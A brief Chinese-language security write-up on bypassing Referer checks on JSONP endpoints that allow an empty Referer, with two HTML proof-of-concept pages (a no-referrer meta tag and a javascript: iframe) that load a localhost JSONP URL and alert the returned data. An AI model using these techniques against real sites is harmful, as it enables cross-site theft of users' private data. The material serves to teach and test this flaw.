有时候开发同学为了测试方便，JSONP接口限制了Referer，但是直接访问也就是空Referer没有限制。

正常来讲，前端发起的请求默认都会带着Referer，所以简单说下如何绕过空Referer。

### Poc 1


```html
<html>
<meta name="referrer" content="no-referrer" />

<script>
	function test(data){
		alert(data.name);
	}
</script>
<script src=http://localhost:8080/jsonp/emptyReferer?callback=test></script>
</html>

```

### Poc2

```html
<iframe src="javascript:'<script>function test(data){alert(data.name);}</script><script src=http://localhost:8080/jsonp/emptyReferer?callback=test></script>'"></iframe>
```

### Reference

- https://stackoverflow.com/questions/6817595/remove-http-referer